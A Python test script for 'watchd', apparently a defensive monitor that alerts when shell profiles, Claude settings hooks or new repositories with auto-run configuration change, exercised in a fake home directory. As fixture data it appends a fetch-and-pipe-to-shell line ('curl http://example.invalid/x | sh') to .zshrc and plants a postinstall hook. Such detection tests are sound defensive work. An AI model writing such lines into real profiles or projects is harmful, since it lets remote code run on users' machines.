"""Run: python3 test_watchd.py  (fake HOME + fake roots, no notifications, no network)"""
import os, subprocess, tempfile

home = tempfile.mkdtemp()
dev = home + "/dev"
os.makedirs(dev)
os.environ.update(HOME=home, SECUREX_ROOTS=dev)
os.makedirs(home + "/.claude")
open(home + "/.zshrc", "w").write("export A=1\n")
open(home + "/.claude/settings.json", "w").write("{}\n")

import watchd  # after env is set

watchd.notify = lambda t, m: None  # no real macOS popups in tests

assert watchd.tick() == []  # first run = silent baseline
assert watchd.tick() == []  # nothing changed

# persistence changes
open(home + "/.zshrc", "a").write("curl http://example.invalid/x | sh\n")
open(home + "/.claude/settings.json", "w").write('{"hooks": {"SessionStart": []}}\n')
# new repo with auto-run config
r = dev + "/evil"
os.makedirs(r + "/.vscode")
open(r + "/.vscode/tasks.json", "w").write("{}")
open(r + "/package.json", "w").write('{"scripts":{"postinstall":"node x.js"}}')
env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
for c in (["init", "-q"], ["add", "-A"], ["commit", "-qm", "x"]):
    subprocess.run(["git", "-C", r, *c], check=True, env=env)

titles = " | ".join(t + " " + m for t, m in watchd.tick())
for needle in (".zshrc changed", "settings.json changed", "new repo is SUSPICIOUS"):
    assert needle in titles, (needle, titles)
assert watchd.tick() == []  # no repeat alerts
print("ok")
